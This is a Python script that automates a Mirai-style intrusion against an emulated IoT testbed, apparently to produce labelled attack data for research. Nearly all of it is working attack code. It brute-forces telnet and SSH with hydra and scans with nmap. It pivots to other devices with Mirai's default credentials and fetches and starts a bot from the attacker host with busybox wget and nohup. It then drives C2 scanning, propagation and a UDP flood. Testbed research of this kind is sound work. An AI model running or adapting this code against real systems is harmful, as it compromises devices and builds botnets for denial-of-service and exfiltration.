#!/usr/bin/env python3
"""Staged intrusion against ONE emulated testbed run, with real tools, on a 60-s window clock.

Stages (as the simulator's kill chain): entry (hydra over the internet side against the camera's telnet that the
gateway forwards, then a telnet login), recon (nmap host discovery and a port scan, run in the foothold's shell),
lateral (hydra from the foothold against every telnet/ssh service found, telnet/ssh login, the Mirai-style bot
fetched from the attacker and started), c2 (bots beacon to the C2), then a Mirai-style propagation phase
(C2 'SCAN': bots probe the LAN for telnet and try default credentials; the loader logs in to every reported
device through the foothold and starts a bot; labelled lateral) and impact (C2 'UDP': a short UDP flood to
the testbed's sink address). Timing, tool options and target order are drawn from the run seed.

Every target is checked against the run's own address ranges before use; nothing else is ever contacted.
TB_QUIET=1 runs the quiet, hands-on variant instead (main_quiet): a few spaced single login attempts instead of
hydra, passive ARP-table discovery and a slow connect scan (nmap -T1) of a few hosts and ports, one or two
spaced login attempts per lateral target with default credentials, bots with a 60-120 s heartbeat and no
scanning, long idle periods between actions, and a low-rate UDP stream to the sink as the impact (exfiltration).
Usage: campaign.py RUNDIR CAL_WINDOWS SEED   (events -> RUNDIR/events.jsonl, transcript -> RUNDIR/session.log)"""
import json, os, random, re, sys, time
import pexpect

RUN, CAL, SEED = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
cfg = json.load(open(os.path.join(RUN, 'config.json')))
K, PFX = cfg['K'], cfg['lan_prefix']; ATT = cfg['att_ip']; WIN = float(os.environ.get('TB_WIN', 60))   # TB_WIN: only for quick tests
HERE = os.path.dirname(os.path.abspath(__file__))
R = random.Random(SEED)
EV = open(os.path.join(RUN, 'events.jsonl'), 'a', buffering=1)
DEV = {d['ip']: d['name'] for d in cfg['devices']}
TEL = {d['name']: d['telnet'] for d in cfg['devices']}
PROMPT = r'[\w\-]+[#$] $'


def inside(ip):
    return ip.startswith(PFX) or ip == cfg['gw_wan'] or ip == cfg['sink']


def log(stage, act, src, dst=None, ok=None, t0=None, **k):
    EV.write(json.dumps(dict(t0=t0 or time.time(), t1=time.time(), stage=stage, act=act, src=src, dst=dst, ok=ok, **k)) + '\n')


def wait_window(k):
    """sleep until the start of window k (relative to the run start), plus a random offset inside it"""
    t = cfg['t_start'] + k * WIN + R.uniform(0, 20)
    while time.time() < t:
        time.sleep(min(5, t - time.time()))


def now_w():
    return (time.time() - cfg['t_start']) / WIN


def idle(lo, hi):
    wait_window(int(now_w()) + R.randint(lo, hi))


class Shell:
    def __init__(self):
        self.p = pexpect.spawn(f'ip netns exec st{K}_att telnet {cfg["gw_wan"]} 2323', encoding='utf-8',
                               codec_errors='replace', timeout=60)
        self.p.logfile_read = open(os.path.join(RUN, 'session.log'), 'a')

    def login(self, u, pw):
        self.p.expect('login: '); self.p.sendline(u); self.p.expect('Password: '); self.p.sendline(pw)
        self.p.expect(PROMPT)

    def run(self, cmd, timeout=600):
        self.p.sendline(cmd); self.p.expect(PROMPT, timeout=timeout)
        out = self.p.before
        return out.split('\n', 1)[1] if '\n' in out else out


def hydra(sh, ip, svc, tasks):
    assert inside(ip)
    out = sh.run(f'hydra -L {HERE}/users.txt -P {HERE}/pass.txt -t {tasks} -f -I {svc}://{ip} 2>&1 | grep -E "host:|valid"', 900)
    m = re.search(r'login: (\S+)\s+password: (\S+)', out)
    return (m.group(1), m.group(2)) if m else None


QUIET = os.environ.get('TB_QUIET') == '1'


def drop_bot(sh, name):
    q = ' quiet' if QUIET else ''
    sh.run(f'busybox wget -q -O /tmp/.b_{K}_{name}.py http://{ATT}:8000/b && '
           f'(nohup python3 /tmp/.b_{K}_{name}.py {ATT} 4444 {name} {PFX}{q} >/dev/null 2>&1 &)', 60)


def lateral_login(sh, src, ip, svc, cred):
    """log in from the foothold's shell to ip, start a bot there, come back"""
    name = DEV[ip]; u, pw = cred; p = sh.p
    if svc == 'telnet':
        p.sendline(f'telnet {ip}'); p.expect('login: '); p.sendline(u); p.expect('Password: '); p.sendline(pw)
    else:
        p.sendline(f'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null {u}@{ip}')
        p.expect('assword: '); p.sendline(pw)
        p.expect(r'\$ '); p.sendline(f"export PS1='{name}$ '")
    p.expect(PROMPT)
    sh.run('uname -a; id', 60)
    drop_bot(sh, name)
    p.sendline('exit'); p.expect(PROMPT, timeout=60)


def main():
    t0 = R.randint(16, 40)
    plan = dict(t0=t0, entry_tasks=R.choice([1, 2, 4]), timing=R.choice([2, 3, 4]), lat_tasks=R.choice([1, 2, 4]),
                try_ssh=R.random() < 0.6, max_held=R.choice([3, 4]), scan_rate=R.choice([1, 3, 6]),
                pps=R.choice([50, 100, 200]))
    json.dump(plan, open(os.path.join(RUN, 'plan.json'), 'w'))
    held = []
    wait_window(CAL + t0)
    # ---- entry
    ts = time.time(); ent = cfg['entry']
    out = os.popen(f'ip netns exec st{K}_att hydra -L {HERE}/users.txt -P {HERE}/pass.txt -t {plan["entry_tasks"]} -f -I '
                   f'telnet://{cfg["gw_wan"]}:2323 2>&1').read()
    m = re.search(r'login: (\S+)\s+password: (\S+)', out)
    log('entry', 'hydra-telnet', 'attacker', ent, ok=bool(m), t0=ts)
    if not m:
        return
    idle(0, 2)
    ts = time.time(); sh = Shell(); sh.login(m.group(1), m.group(2)); sh.run('uname -a; id; cat /proc/cpuinfo | head -5')
    log('entry', 'telnet-login', 'attacker', ent, ok=True, t0=ts); held.append(ent)
    idle(1, 4)
    # ---- recon
    ts = time.time()
    out = sh.run(f'nmap -sn -n -T{plan["timing"]} {PFX}0/24 -oG - | grep Up')
    hosts = [h for h in re.findall(r'Host: (\S+)', out) if inside(h) and DEV.get(h) != ent]
    log('recon', 'nmap-ping', ent, None, ok=True, t0=ts, hosts=len(hosts))
    idle(0, 2)
    ts = time.time()
    out = sh.run(f'nmap -sS -n -T{plan["timing"]} -p 21,22,23,80,443,554,1883,2323,8080,9100 {" ".join(hosts)} -oG -', 1200)
    svc = {}
    for line in out.splitlines():
        mm = re.match(r'Host: (\S+).*Ports: (.*)', line)
        if mm:
            svc[mm.group(1)] = [int(x.split('/')[0]) for x in mm.group(2).split(', ') if '/open/' in x]
    log('recon', 'nmap-ports', ent, None, ok=True, t0=ts, services={DEV.get(k, k): v for k, v in svc.items()})
    idle(1, 3)
    # ---- lateral: hands-on brute force and login
    targets = [(ip, 'telnet') for ip, ps in svc.items() if 23 in ps] + \
              [(ip, 'ssh') for ip, ps in svc.items() if 22 in ps and plan['try_ssh']]
    R.shuffle(targets)
    for ip, s in targets:
        if len(held) >= plan['max_held']:
            break
        ts = time.time(); cred = hydra(sh, ip, s, plan['lat_tasks'])
        log('lateral', f'hydra-{s}', ent, DEV[ip], ok=bool(cred), t0=ts)
        if cred:
            ts = time.time()
            try:
                lateral_login(sh, ent, ip, s, cred); held.append(DEV[ip])
                log('lateral', f'{s}-login-bot', ent, DEV[ip], ok=True, t0=ts)
            except Exception as e:
                log('lateral', f'{s}-login-bot', ent, DEV[ip], ok=False, t0=ts, err=str(e)[:200])
                sh.p.sendcontrol(']'); sh.p.sendline('quit'); sh.p.expect(PROMPT, timeout=30)
        idle(1, 4)
    # the foothold joins the botnet last
    ts = time.time(); drop_bot(sh, ent); log('lateral', 'bot-foothold', ent, ent, ok=True, t0=ts)
    # ---- c2: bots beacon, attacker waits
    ts = time.time(); idle(3, 8); log('c2', 'beacon', None, None, ok=True, t0=ts, bots=list(held))
    # ---- Mirai-style propagation: bots scan the LAN and brute-force telnet; the loader infects what they report
    cmd = open(os.path.join(RUN, 'c2.cmd'), 'a', buffering=1); c2log = os.path.join(RUN, 'c2.log')
    dur = R.randint(3, 6) * WIN
    ts = time.time(); cmd.write(f'SCAN {plan["scan_rate"]} {dur:.0f}\n'); seen = set()
    while time.time() < ts + dur:
        time.sleep(5)
        for line in open(c2log):
            e = json.loads(line)
            if e['ev'] == 'found' and e['ip'] not in seen and inside(e['ip']):
                seen.add(e['ip']); name = DEV.get(e['ip'])
                log('lateral', 'bot-report', e['bot'], name, ok=True, t0=e['t'])
                if name and name not in held:
                    t1 = time.time()
                    try:
                        lateral_login(sh, ent, e['ip'], 'telnet', (e['user'], e['pw'])); held.append(name)
                        log('lateral', 'loader-infect', ent, name, ok=True, t0=t1)
                    except Exception as ex:
                        log('lateral', 'loader-infect', ent, name, ok=False, t0=t1, err=str(ex)[:200])
    log('lateral', 'bot-scan', None, None, ok=True, t0=ts, bots=list(held))
    ts = time.time(); idle(1, 3); log('c2', 'beacon', None, None, ok=True, t0=ts, bots=list(held))
    # ---- impact: UDP flood to the testbed sink
    dur = R.randint(3, 5) * WIN
    ts = time.time(); cmd.write(f'UDP {cfg["sink"]} {dur:.0f} {plan["pps"]}\n'); time.sleep(dur)
    cmd.write('STOP\n'); log('impact', 'udp-flood', None, None, ok=True, t0=ts, bots=list(held))
    json.dump(dict(plan, held=held), open(os.path.join(RUN, 'plan.json'), 'w'))


DEFAULTS = [('root', 'xc3511'), ('root', 'vizxv'), ('admin', 'admin'), ('admin', '1234'), ('user', 'user'), ('root', 'admin')]


def try_login_wan(u, pw):
    """one telnet login attempt from the attacker to the forwarded camera port; True if it gives a shell"""
    p = pexpect.spawn(f'ip netns exec st{K}_att telnet {cfg["gw_wan"]} 2323', encoding='utf-8', codec_errors='replace', timeout=30)
    try:
        p.expect('login: '); p.sendline(u); p.expect('Password: '); p.sendline(pw)
        return p.expect([PROMPT, 'login: ', 'incorrect', pexpect.TIMEOUT, pexpect.EOF], timeout=20) == 0
    finally:
        p.close(force=True)


def try_login_lan(sh, ip, cred):
    """one telnet attempt from the foothold's shell; on success start a quiet bot and come back"""
    p = sh.p; name = DEV[ip]; u, pw = cred
    p.sendline(f'telnet {ip}'); p.expect('login: '); p.sendline(u); p.expect('Password: '); p.sendline(pw)
    i = p.expect(['Login incorrect', PROMPT, pexpect.TIMEOUT], timeout=20)
    if i == 1 and p.after.startswith(name):
        sh.run('id', 60); drop_bot(sh, name); p.sendline('exit'); p.expect(PROMPT, timeout=60)
        return True
    if i == 0:          # the device closes the connection after one failed login: back at the foothold
        p.expect(PROMPT, timeout=30)
        return False
    p.sendcontrol(']'); p.sendline('quit'); p.expect(PROMPT, timeout=30)
    return False


def main_quiet():
    t0 = R.randint(16, 40)
    plan = dict(mode='quiet', t0=t0, entry_fail=R.randint(0, 2), max_held=R.choice([3, 4]), n_scan=R.randint(3, 5),
                pps=R.choice([10, 20, 40]))
    json.dump(plan, open(os.path.join(RUN, 'plan.json'), 'w'))
    held = []; ent = cfg['entry']; good = TEL[ent]
    wait_window(CAL + t0)
    # ---- entry: a few spaced single login attempts with guessed credentials, then the right one
    wrong = [c for c in DEFAULTS if tuple(c) != tuple(good)]
    for c in R.sample(wrong, plan['entry_fail']):
        ts = time.time(); ok = try_login_wan(*c); log('entry', 'telnet-try', 'attacker', ent, ok=ok, t0=ts); idle(1, 3)
    ts = time.time(); sh = Shell(); sh.login(*good); sh.run('id')
    log('entry', 'telnet-login', 'attacker', ent, ok=True, t0=ts); held.append(ent)
    idle(4, 10)
    # ---- recon: passive neighbour table, then a slow connect scan of a few hosts on two ports
    ts = time.time(); out = sh.run('cat /proc/net/arp')
    hosts = [h for h in re.findall(r'^(\d+\.\d+\.\d+\.\d+)', out, re.M) if inside(h) and DEV.get(h) not in (None, ent, 'hub')]
    log('recon', 'arp-read', ent, None, ok=True, t0=ts, hosts=len(hosts))
    if len(hosts) < plan['n_scan']:     # neighbour table too small: the camera's subnet is known, pick from it
        hosts = [d['ip'] for d in cfg['devices'] if d['name'] not in (ent, 'hub')]
    R.shuffle(hosts); hosts = hosts[:plan['n_scan']]
    idle(1, 3)
    ts = time.time()
    out = sh.run(f'nmap -sT -Pn -n -T1 -p 22,23 {" ".join(hosts)} -oG -', 1800)
    svc = {}
    for line in out.splitlines():
        mm = re.match(r'Host: (\S+).*Ports: (.*)', line)
        if mm:
            svc[mm.group(1)] = [int(x.split('/')[0]) for x in mm.group(2).split(', ') if '/open/' in x]
    log('recon', 'nmap-ports', ent, None, ok=True, t0=ts, services={DEV.get(k, k): v for k, v in svc.items()})
    idle(4, 10)
    # ---- lateral: one or two spaced default-credential attempts per telnet target
    targets = [ip for ip, ps in svc.items() if 23 in ps]; R.shuffle(targets)
    for ip in targets:
        if len(held) >= plan['max_held']:
            break
        creds = R.sample(DEFAULTS, 2)
        if R.random() < 0.6 and TEL.get(DEV[ip]) and tuple(TEL[DEV[ip]]) in DEFAULTS:   # it knows this vendor's default
            creds[1] = tuple(TEL[DEV[ip]])
        for c in creds:
            ts = time.time()
            try:
                ok = try_login_lan(sh, ip, c)
            except Exception as e:
                ok = False; sh.p.sendcontrol(']'); sh.p.sendline('quit'); sh.p.expect(PROMPT, timeout=30)
            log('lateral', 'telnet-login-bot' if ok else 'telnet-try', ent, DEV[ip], ok=ok, t0=ts)
            if ok:
                held.append(DEV[ip]); break
            idle(1, 3)
        idle(4, 10)
    ts = time.time(); drop_bot(sh, ent); log('lateral', 'bot-foothold', ent, ent, ok=True, t0=ts)
    # ---- c2: quiet beacons only
    ts = time.time(); idle(8, 15); log('c2', 'beacon', None, None, ok=True, t0=ts, bots=list(held))
    # ---- impact: low-rate UDP stream from the bots to the sink (exfiltration)
    cmd = open(os.path.join(RUN, 'c2.cmd'), 'a', buffering=1)
    dur = R.randint(3, 5) * WIN
    ts = time.time(); cmd.write(f'UDP {cfg["sink"]} {dur:.0f} {plan["pps"]}\n'); time.sleep(dur)
    cmd.write('STOP\n'); log('impact', 'udp-exfil', None, None, ok=True, t0=ts, bots=list(held))
    json.dump(dict(plan, held=held), open(os.path.join(RUN, 'plan.json'), 'w'))


main_quiet() if QUIET else main()
